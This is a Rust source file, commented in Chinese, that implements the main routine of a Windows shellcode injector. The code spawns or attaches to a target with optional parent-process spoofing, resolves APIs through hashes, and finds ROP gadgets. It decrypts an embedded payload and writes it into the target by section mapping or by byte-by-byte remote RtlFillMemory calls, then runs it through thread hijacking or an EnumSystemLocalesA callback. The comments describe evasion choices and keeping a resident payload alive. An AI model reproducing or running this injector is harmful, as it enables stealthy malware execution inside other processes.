//! 注入主流程

use crate::config;

use crate::gadget;
use crate::hijack;
use crate::ppid;
use crate::section;
use crate::sys;
use std::ffi::c_void;
use std::time::Duration;

/// 通过动态解析拿到的远程函数地址
struct Remote {
    virtual_alloc: u64,
    rtl_fill_memory: u64,
}

/// 解析远程函数地址。
///
/// 必须用运行时的真实地址，不能用 `sys::VirtualAlloc as usize`：
/// MSVC 下那是 kernel32 真地址，但 GNU（mingw import library）下
/// 拿到的是本程序 IAT 里的 thunk，写进目标进程会直接崩。
fn resolve_remote() -> Result<Remote, String> {
    let virtual_alloc = crate::api::resolve(mh!("kernel32.dll"), fh!("VirtualAlloc"))
        .ok_or("e1")?;
    let rtl_fill_memory = crate::api::resolve(mh!("ntdll.dll"), fh!("RtlFillMemory"))
        .ok_or("e2")?;
    Ok(Remote {
        virtual_alloc: virtual_alloc as u64,
        rtl_fill_memory: rtl_fill_memory as u64,
    })
}

/// EnumWindows 扫描结果：目标进程的顶层窗口句柄与所属线程
struct WindowScan {
    pid: u32,
    hwnds: Vec<*mut c_void>,
    tids: Vec<u32>,
}

unsafe extern "system" fn scan_window(hwnd: *mut c_void, lparam: isize) -> i32 {
    let scan = &mut *(lparam as *mut WindowScan);
    let mut owner = 0u32;
    crate::dynapi::get_window_thread_process_id()(hwnd, &mut owner);
    if owner == scan.pid {
        scan.hwnds.push(hwnd);
        if !scan.tids.contains(&owner) {
            scan.tids.push(owner);
        }
    }
    1 // 继续枚举
}

fn scan_windows(pid: u32) -> WindowScan {
    let mut scan = WindowScan {
        pid,
        hwnds: Vec::new(),
        tids: Vec::new(),
    };
    unsafe {
        crate::dynapi::enum_windows()(scan_window, &mut scan as *mut _ as isize);
    }
    scan
}

/// 等目标出现任意顶层窗口（不管可见与否），表示界面/消息泵已经建好。
fn wait_for_top_window(pid: u32, timeout: Duration) -> bool {
    let start = std::time::Instant::now();
    while start.elapsed() < timeout {
        if !scan_windows(pid).hwnds.is_empty() {
            log!("目标窗口已建立，耗时 {}ms", start.elapsed().as_millis());
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    log!("等待窗口超时（{}ms），继续注入", timeout.as_millis());
    false
}

/// 把线程的挂起计数清到 0，让它真正开跑。
/// 挂起启动的主线程计数是 1，hijack 内部 Suspend+Resume 后仍剩 1。
fn resume_fully(h_thread: *mut c_void) {
    loop {
        let previous = unsafe { crate::dynapi::resume_thread()(h_thread) };
        if previous == 0 || previous == u32::MAX {
            break;
        }
    }
}

pub fn run() -> Result<(), String> {
    // 1. 获取目标 PID
    //    attach —— 只注入已运行进程，找不到就失败
    //    auto   —— 优先注入已运行进程，没有才启动
    //    spawn  —— 总是启动新进程
    let (pid, spawned, suspended_thread) = if config::INJECT_MODE == "spawn" {
        // spawn 模式：不管 hijack 还是 callback，都挂起启动。
        // 主线程停在入口，目标自身的初始化（建窗口等）一行都还没跑，
        // 直接截住它执行载荷，进程全程不会有界面。
        let (pid, h_thread) = ppid::spawn_suspended(config::TARGET)
            .ok_or("e3")?;
        if config::PPID_SPOOF {
            log!(
                "目标: {} (PID {}, 挂起)，父进程伪装为 {}",
                config::TARGET,
                pid,
                config::PPID_PARENT
            );
        } else {
            log!("目标: {} (PID {}, 挂起)", config::TARGET, pid);
        }
        (pid, true, Some(h_thread))
    } else {
        // attach / auto 都先找已运行的进程
        match ppid::pick_running(config::TARGET, config::ATTACH_PICK) {
            Some(pid) => {
                log!(
                    "attach: {} (PID {})，选择策略 {}",
                    config::TARGET,
                    pid,
                    config::ATTACH_PICK
                );
                (pid, false, None)
            }
            None if config::INJECT_MODE == "auto" => {
                // auto 模式：没有已运行实例，退回启动
                let pid = ppid::spawn(config::TARGET)
                    .ok_or("e4")?;
                log!("auto: 未发现运行实例，已启动 {} (PID {})", config::TARGET, pid);
                (pid, true, None)
            }
            None => {
                return Err(format!(
                    "没有找到正在运行的 {}（attach 模式不会自动启动）",
                    config::TARGET
                ))
            }
        }
    };

    // 挂起启动的目标不需要等待：主线程停在入口，目标自己的初始化根本没开始。
    // 非挂起模式（attach/auto/callback）仍然等界面线程建好再注入。
    if suspended_thread.is_none() {
        if spawned {
            wait_for_top_window(pid, Duration::from_millis(6000));
        } else {
            std::thread::sleep(Duration::from_millis(100));
        }
    }

    unsafe {
        let h_process = crate::dynapi::open_process()(sys::PROCESS_ALL_ACCESS, 0, pid);
        if h_process.is_null() || h_process as isize == -1 {
            return Err("e5".into());
        }

        // 2. 找 gadget
        let layout = gadget::discover(h_process).ok_or("e6")?;
        log!(
            "ret=0x{:X} park=0x{:X} pops={}/{}/{}/{} frames={}",
            layout.ret,
            layout.park,
            layout.pops.rcx.address,
            layout.pops.rdx.address,
            layout.pops.r8.address,
            layout.pops.r9.address,
            layout.frame_count
        );

        // 3. 找线程。
        //    挂起模式直接用主线程（它还没执行过任何目标代码）；
        //    否则避开持顶层窗口的线程，防止窗口失去消息泵。
        let h_thread = if let Some(h) = suspended_thread {
            h
        } else {
            let avoid = scan_windows(pid).tids;
            hijack::find_thread(h_process, pid, &layout, &avoid)
                .ok_or("e7")?
        };
        log!("劫持线程 TID: {}", crate::dynapi::get_thread_id()(h_thread));

        let remote = resolve_remote()?;
        // 运行时解密载荷
        let shellcode = config::shellcode();
        if shellcode.is_empty() {
            return Err("e8".into());
        }

        // 4/5. 写入载荷，两种方式
        let alloc = if config::WRITE_METHOD == "section" {
            // section 映射：loader 本地调用 NtCreateSection/NtMapViewOfSection，
            // 目标进程直接出现一块可执行映射，不经过跨进程写内存，
            // 也不需要线程劫持参与写入。
            //
            // 回调模式下加一次性跳板：EnumSystemLocalesA 会对每个 locale
            // 反复回调同一个函数指针，不返回的载荷会被重入几百次。
            let once = config::TRIGGER_METHOD == "callback";
            let mapped = section::map_into(h_process, &shellcode, true, once)
                .ok_or("e9")?;
            log!(
                "section 映射: entry=0x{:X} payload=0x{:X} ({} 字节, 跳板={})",
                mapped.entry,
                mapped.address,
                shellcode.len(),
                once
            );
            // 目标视图是独立引用，loader 这边关掉句柄不影响它
            mapped.entry
        } else {
            // rtlfill：逐字节远程调用 RtlFillMemory
            let size = (shellcode.len() + 0xFFF) & !0xFFF;
            let alloc = hijack::call(
                h_process,
                h_thread,
                &layout,
                [
                    0,
                    size as u64,
                    (sys::MEM_COMMIT | sys::MEM_RESERVE) as u64,
                    sys::PAGE_EXECUTE_READWRITE as u64,
                ],
                remote.virtual_alloc,
            )
            .ok_or("e10")?;
            if alloc == 0 {
                return Err("e11".into());
            }
            log!("分配: 0x{:X} ({} 字节)", alloc, size);

            for (i, &byte) in shellcode.iter().enumerate() {
                hijack::call(
                    h_process,
                    h_thread,
                    &layout,
                    [alloc + i as u64, 1, byte as u64, 0],
                    remote.rtl_fill_memory,
                )
                .ok_or(format!("e12:{}", i))?;
            }
            log!("写入完成: {} 字节", shellcode.len());
            alloc
        };

        // 6. 执行
        if config::TRIGGER_METHOD == "callback" {
            // 回调执行族：劫持线程去调 EnumSystemLocalesA，
            // 把载荷地址当回调函数指针传进去，由系统用正常的 call 调用。
            // 栈上是 kernel32 里的合法返回地址，比直接 ret 到载荷自然。
            let enumerator = crate::api::resolve(mh!("kernel32.dll"), fh!("EnumSystemLocalesA"))
                .ok_or("e13")?;
            log!("回调触发: EnumSystemLocalesA(0x{:X})", alloc);

            // 劫持线程去执行回调。必须保存原上下文：执行完要还回去，
            // 否则被劫持线程停在 park 的 `jmp $` 上永远空转，
            // 如果它恰好是消息线程或持有锁的线程，目标进程就会冻住。
            let original = hijack::hijack(
                h_process,
                h_thread,
                &layout,
                [alloc, 0x2, 0, 0],
                enumerator as u64,
            )
            .ok_or("e14")?;
            resume_fully(h_thread);

            // 线程可能阻塞在 GetMessage，改的 RIP/RSP 要等它返回用户态才生效。
            // 发几次 WM_NULL 把它叫醒。
            for _ in 0..20 {
                if hijack::wake(h_thread) {
                    break;
                }
                std::thread::sleep(Duration::from_millis(5));
            }

            // 等回调跑完回到 park：
            //   - 载荷返回了（或把自己转到了别的线程）→ 把原上下文还回去，
            //     线程恢复正常，目标不受影响
            //   - 载荷常驻不返回 → 超时，这时线程归载荷所有，不动它
            if hijack::wait_park(h_thread, layout.park, Duration::from_millis(2500)).is_some() {
                hijack::restore(h_thread, &original);
                log!("载荷已返回，线程上下文已恢复");
            } else {
                log!("载荷未返回，线程由载荷占用");
            }
            log!("已执行（callback）");
        } else {
            // 直接劫持 RIP 跳到载荷
            let original = hijack::hijack(h_process, h_thread, &layout, [0; 4], alloc)
                .ok_or("e15")?;
            resume_fully(h_thread);

            // 线程可能在消息等待里，叫醒让它尽快执行
            for _ in 0..20 {
                if hijack::wake(h_thread) {
                    break;
                }
                std::thread::sleep(Duration::from_millis(5));
            }

            if hijack::wait_park(h_thread, layout.park, Duration::from_millis(3000)).is_some() {
                // 载荷跑完回到 park，线程可以还回去
                hijack::restore(h_thread, &original);
                log!("载荷已返回，线程已恢复");
            } else {
                // 常驻载荷不会返回，线程归它所有。
                // 这里绝不能 restore：那会把正在跑的载荷从线程上拽下来。
                log!("载荷未返回，线程由载荷占用");
            }
            log!("已执行（hijack）");
        }

        let _ = h_process as *mut c_void;
    }

    Ok(())
}
